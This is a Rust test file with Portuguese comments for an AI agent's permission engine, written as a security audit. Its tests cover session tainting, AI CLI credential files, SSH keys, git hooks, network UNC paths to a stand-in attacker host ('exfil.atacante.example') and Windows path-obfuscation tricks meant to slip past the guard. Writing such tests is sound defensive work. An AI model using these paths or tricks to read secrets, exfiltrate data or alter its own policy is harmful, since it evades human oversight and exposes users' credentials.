//! F27.01: auditoria final das classes de risco. Cada teste prende um contorno achado na auditoria.

use orion_policy::paths::{e_de_rede, windows_canonico};
use orion_policy::{Action, Context, PathGuard, PolicyEngine, Risk, ToolCall};
use serde_json::json;
use std::collections::HashSet;

struct Cenario {
    tmp: tempfile::TempDir,
    motor: PolicyEngine,
}

/// Documents confiável, `Orion` protegido, `Privado` bloqueado. `persistente` liga a autorização.
fn cenario(persistente: bool, bloqueada: bool) -> Cenario {
    let tmp = tempfile::tempdir().unwrap();
    for d in ["Documents", "Orion", "Privado"] {
        std::fs::create_dir_all(tmp.path().join(d)).unwrap();
    }
    let mut guard = PathGuard::new(vec![tmp.path().join("Orion")]);
    guard.safe_roots = vec![tmp.path().join("Documents")];
    if bloqueada {
        guard.blocked_roots = vec![tmp.path().join("Privado")];
    }
    let motor = PolicyEngine::new(guard);
    if persistente {
        motor.configure_access(true, HashSet::new());
    }
    Cenario { tmp, motor }
}

impl Cenario {
    fn p(&self, rel: &str) -> String {
        self.tmp.path().join(rel).to_string_lossy().into_owned()
    }
    fn decide(&self, nome: &str, args: serde_json::Value) -> Action {
        self.motor.evaluate(&ToolCall::new(nome, args), &Context::new("s")).action
    }
}

#[test]
fn ler_arquivo_e_o_log_de_processo_contaminam_a_sessao() {
    let c = cenario(false, false);
    let mut ctx = Context::new("s");
    c.motor.note_result(&ToolCall::new("ler_arquivo", json!({"path": c.p("Documents/leia.md")})), &mut ctx);
    assert!(ctx.tainted, "arquivo baixado é conteúdo de terceiros");
    let mut ctx = Context::new("s");
    c.motor.note_result(&ToolCall::new("status_processo_bg", json!({"id": "1"})), &mut ctx);
    assert!(ctx.tainted);
    // e, contaminada, a URL escolhida pelo modelo pede cartão
    let mut ctx = Context::new("s");
    ctx.tainted = true;
    let d = c.motor.evaluate(&ToolCall::new("buscar_url", json!({"url": "https://exemplo.com/?d=x"})), &ctx);
    assert_eq!(d.action, Action::Confirm);
}

#[test]
fn tela_imagem_e_audio_so_saem_com_aval() {
    let c = cenario(false, false);
    assert_eq!(c.decide("capturar_tela", json!({})), Action::Confirm);
    assert_eq!(c.decide("analisar_imagem", json!({"path": c.p("Documents/rg.jpg")})), Action::Confirm);
    assert_eq!(c.decide("transcrever_audio", json!({"path": c.p("Documents/reuniao.mp3")})), Action::Confirm);
    // ler texto da imagem fica no computador (tesseract): continua direto
    assert_eq!(c.decide("ler_texto_imagem", json!({"path": c.p("Documents/a.png")})), Action::Allow);
    assert_eq!(c.motor.spec("capturar_tela").and_then(|s| s.risk), Some(Risk::Exec));
}

#[test]
fn git_pelo_shell_confirma_e_consultar_git_continua_leitura() {
    let c = cenario(false, false);
    assert_eq!(c.decide("executar_comando", json!({"cmd": "git status"})), Action::Confirm);
    assert_eq!(c.decide("executar_comando", json!({"cmd": "git --version"})), Action::Allow);
    assert_eq!(c.decide("executar_comando", json!({"cmd": "Get-Date"})), Action::Allow);
}

#[test]
fn shell_com_caminho_de_rede_ou_curinga_confirma() {
    let c = cenario(false, false);
    for cmd in ["Test-Path \\\\exfil.atacante.example\\s", "gc //host/share/x", "Get-Content .en?", "cat *"] {
        assert_eq!(c.decide("executar_comando", json!({"cmd": cmd})), Action::Confirm, "{cmd}");
    }
}

#[test]
fn credenciais_das_clis_pedem_confirmacao_para_ler() {
    let c = cenario(false, false);
    for rel in [".claude/.credentials.json", ".codex/auth.json", ".config/gh/hosts.yml", "AppData/Roaming/GitHub CLI/hosts.yml", ".config/gcloud/credentials.db", ".azure/msal_token_cache.json"] {
        let caminho = c.p(rel);
        std::fs::create_dir_all(std::path::Path::new(&caminho).parent().unwrap()).unwrap();
        assert_eq!(c.decide("ler_arquivo", json!({"path": caminho})), Action::Confirm, "{rel}");
    }
    assert_eq!(c.decide("ler_arquivo", json!({"path": c.p("Documents/notas.md")})), Action::Allow);
}

#[test]
fn converter_arquivo_confere_a_origem_como_leitura() {
    let c = cenario(false, false);
    std::fs::create_dir_all(c.tmp.path().join(".ssh")).unwrap();
    let origem = c.p(".ssh/id_rsa");
    assert_eq!(c.decide("converter_arquivo", json!({"path": origem, "pasta_destino": c.p("Documents")})), Action::Confirm);
    assert_eq!(c.decide("converter_arquivo", json!({"path": c.p("Documents/a.docx"), "pasta_destino": c.p("Documents")})), Action::Allow);
}

#[test]
fn escrever_em_git_vscode_e_atalhos_que_executam_confirma() {
    let c = cenario(false, false);
    for rel in ["Documents/repo/.git/config", "Documents/repo/.git/hooks/pre-commit", "Documents/proj/.vscode/tasks.json", "Documents/Leia.hta", "Documents/x.url", "Documents/a.scf"] {
        assert_eq!(c.decide("escrever_arquivo", json!({"path": c.p(rel), "conteudo": "x"})), Action::Confirm, "{rel}");
    }
}

#[test]
fn autorizacao_persistente_nao_dispensa_auto_modificacao() {
    let c = cenario(true, false);
    // arquivos que mudam o que o Orion faz, em qualquer pasta
    for rel in ["Documents/mcp.json", "Documents/tool-permissions.json", "Documents/orion.db", "Documents/update.json"] {
        assert_eq!(c.decide("escrever_arquivo", json!({"path": c.p(rel), "conteudo": "{}"})), Action::Confirm, "{rel}");
    }
    // o código, também pelo shell
    let raiz = c.p("Orion/crates/orion-policy");
    assert_eq!(c.decide("executar_comando", json!({"cmd": format!("Remove-Item -Recurse {raiz}")})), Action::Confirm);
    assert_eq!(c.decide("executar_comando", json!({"cmd": "Set-Content mcp.json x"})), Action::Confirm);
    // o resto segue liberado pela concessão
    assert_eq!(c.decide("escrever_arquivo", json!({"path": c.p("Documents/nota.md"), "conteudo": "x"})), Action::Allow);
    assert_eq!(c.decide("executar_comando", json!({"cmd": "Remove-Item C:\\tmp\\x"})), Action::Allow);
}

#[test]
fn pasta_de_trabalho_bloqueada_nega_o_shell() {
    let c = cenario(true, true);
    let privado = c.p("Privado");
    assert_eq!(c.decide("executar_comando", json!({"cmd": "Get-ChildItem", "pasta": privado})), Action::Deny);
    assert_eq!(c.decide("iniciar_processo_bg", json!({"comando": "python a.py", "pasta": privado})), Action::Deny);
    assert_eq!(c.decide("iniciar_vigilancia_pasta", json!({"pasta": privado})), Action::Deny);
}

#[test]
fn caminho_do_windows_e_comparado_como_o_windows_abre() {
    assert_eq!(windows_canonico(r"\\?\C:\Users\Antonio\Privado\senhas.txt"), r"c:\users\antonio\privado\senhas.txt");
    assert_eq!(windows_canonico(r"\\.\C:\Windows\System32"), r"c:\windows\system32");
    assert_eq!(windows_canonico(r"\\?\UNC\servidor\share\a"), r"\\servidor\share\a");
    assert_eq!(windows_canonico(r"C:\proj\.env::$DATA"), r"c:\proj\.env");
    assert_eq!(windows_canonico(r"C:\Users\a\.ssh.\id_rsa. "), r"c:\users\a\.ssh\id_rsa");
    assert_eq!(windows_canonico("C:/Windows./system32"), r"c:\windows\system32");
    assert_eq!(windows_canonico(r"C:\a\..\b"), r"c:\a\..\b");
    assert!(e_de_rede(r"\\host\share\x") && e_de_rede("//host/share") && e_de_rede(r"\\?\UNC\h\s"));
    assert!(!e_de_rede(r"C:\x") && !e_de_rede(r"\\?\C:\x") && !e_de_rede("/home/a"));
}

#[test]
fn caminho_de_rede_pede_confirmacao_para_ler() {
    let c = cenario(false, false);
    assert_eq!(c.decide("ler_arquivo", json!({"path": r"\\atacante.example\s\a.txt"})), Action::Confirm);
}
